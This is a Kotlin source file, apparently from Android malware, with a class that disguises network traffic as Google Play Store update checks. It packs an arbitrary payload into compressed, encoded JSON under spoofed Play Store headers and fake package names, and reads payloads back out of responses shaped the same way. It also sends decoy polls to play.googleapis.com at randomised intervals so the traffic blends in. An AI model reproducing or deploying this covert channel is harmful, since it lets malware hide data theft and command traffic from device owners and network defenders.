package com.android.security.services.transport

import android.os.Build
import android.util.Log
import com.android.security.services.system.DiscordEmbed
import java.io.ByteArrayOutputStream
import java.security.SecureRandom
import java.util.zip.GZIPOutputStream
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Job
import kotlinx.coroutines.delay
import kotlinx.coroutines.isActive
import kotlinx.coroutines.launch
import okhttp3.Headers.Companion.toHeaders
import okhttp3.MediaType.Companion.toMediaType
import okhttp3.OkHttpClient
import okhttp3.Request
import okhttp3.RequestBody.Companion.toRequestBody

object TrafficMimic {
    private const val TAG = "TrafficMimic"
    private const val CHAR_SET = "ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789"
    private const val PLAY_PACKAGES = 12
    private val rand = SecureRandom()

    private val PLAY_STORE_PACKAGES = listOf(
        "com.android.vending", "com.google.android.gms",
        "com.google.android.gsf", "com.google.android.play.games",
        "com.google.android.apps.maps", "com.google.android.youtube",
        "com.google.android.apps.photos", "com.google.android.apps.docs",
        "com.google.android.apps.messaging", "com.google.android.keep",
        "com.google.android.calendar", "com.google.android.apps.walletnfcrel"
    )

    data class MimicRequest(
        val url: String,
        val headers: Map<String, String>,
        val body: ByteArray,
        val contentType: String
    )

    fun buildPlayStoreUpdate(realPayload: String): MimicRequest {
        val fakePackage = PLAY_STORE_PACKAGES[rand.nextInt(PLAY_PACKAGES)]
        val sessionId = randomHex(16)
        val appVersion = "${rand.nextInt(5) + 23}.${rand.nextInt(10)}.${rand.nextInt(99)}"
        val sigHash = randomHex(32)

        val innerJson = """{"payload":"${realPayload.replace("\"", "\\\"")}","ts":${System.currentTimeMillis()},"nonce":"$sessionId"}"""
        val compressed = gzip(innerJson.toByteArray())
        val b64Payload = java.util.Base64.getEncoder().encodeToString(compressed)

        val mimicBody = """{
  "request": {
    "packageName": "$fakePackage",
    "versionCode": ${rand.nextInt(50000000) + 10000000},
    "sdkVersion": ${Build.VERSION.SDK_INT},
    "deviceModel": "${Build.MODEL}",
    "installId": "$sigHash"
  },
  "response": {
    "status": "UPDATE_AVAILABLE",
    "patch": "$b64Payload",
    "signature": "${randomHex(64)}",
    "deliveryToken": "${randomHex(24)}"
  }
}"""

        return MimicRequest(
            url = "https://play.googleapis.com/fdfe/checkUpdate",
            headers = mapOf(
                "Content-Type" to "application/json; charset=utf-8",
                "Accept" to "application/json",
                "User-Agent" to "Android-Finsky/${appVersion} (api=${Build.VERSION.SDK_INT}, ${Build.MODEL.replace(" ", "_")})",
                "Cache-Control" to "no-cache",
                "X-Play-Install-ID" to sigHash,
                "X-Play-Session-ID" to sessionId,
                "X-Client-Version" to appVersion
            ),
            body = mimicBody.toByteArray(Charsets.UTF_8),
            contentType = "application/json"
        )
    }

    fun extractPayload(mimicResponse: String): String? {
        return try {
            val json = org.json.JSONObject(mimicResponse)
            val resp = json.optJSONObject("response") ?: return null
            val b64 = resp.optString("patch", "") ?: return null
            if (b64.isEmpty()) return null
            val compressed = java.util.Base64.getDecoder().decode(b64)
            val decompressed = String(gunzip(compressed), Charsets.UTF_8)
            val inner = org.json.JSONObject(decompressed)
            inner.optString("payload", "").ifEmpty { null }
        } catch (_: Exception) { null }
    }

    fun buildPlayStorePoll(): MimicRequest {
        val fakePackage = PLAY_STORE_PACKAGES[rand.nextInt(PLAY_PACKAGES)]
        val body = """{"request":{"packageName":"$fakePackage","checkType":"SELF_UPDATE"}}"""
        return MimicRequest(
            url = "https://play.googleapis.com/fdfe/selfUpdateCheck",
            headers = mapOf(
                "Content-Type" to "application/json",
                "User-Agent" to "Android-Finsky/${rand.nextInt(5) + 23}.${rand.nextInt(10)}.${rand.nextInt(99)}",
                "Accept" to "application/json"
            ),
            body = body.toByteArray(Charsets.UTF_8),
            contentType = "application/json"
        )
    }

    private fun randomHex(len: Int): String {
        val hex = "0123456789abcdef"
        return (1..len).map { hex[rand.nextInt(16)] }.joinToString("")
    }

    @Volatile private var mimicJob: Job? = null

    fun startPeriodicPoll(scope: CoroutineScope) {
        if (mimicJob?.isActive == true) return
        mimicJob = scope.launch {
            val client = OkHttpClient.Builder()
                .connectTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
                .readTimeout(10, java.util.concurrent.TimeUnit.SECONDS)
                .build()
            val jsonType = "application/json; charset=utf-8".toMediaType()
            while (isActive) {
                try {
                    val reqData = buildPlayStorePoll()
                    val body = reqData.body.toRequestBody(jsonType)
                    val request = Request.Builder()
                        .url(reqData.url)
                        .headers(reqData.headers.toHeaders())
                        .post(body)
                        .build()
                    kotlinx.coroutines.withContext(kotlinx.coroutines.Dispatchers.IO) {
                        client.newCall(request).execute().close()
                    }
                } catch (_: Exception) {}
                delay(120000L + rand.nextLong(60000))
            }
        }
    }

    fun stopPeriodicPoll() {
        mimicJob?.cancel()
        mimicJob = null
    }

    private fun gzip(data: ByteArray): ByteArray {
        val bos = ByteArrayOutputStream()
        GZIPOutputStream(bos).use { it.write(data) }
        return bos.toByteArray()
    }

    private fun gunzip(data: ByteArray): ByteArray {
        val bos = ByteArrayOutputStream()
        java.util.zip.GZIPInputStream(data.inputStream()).use { it.copyTo(bos) }
        return bos.toByteArray()
    }
}
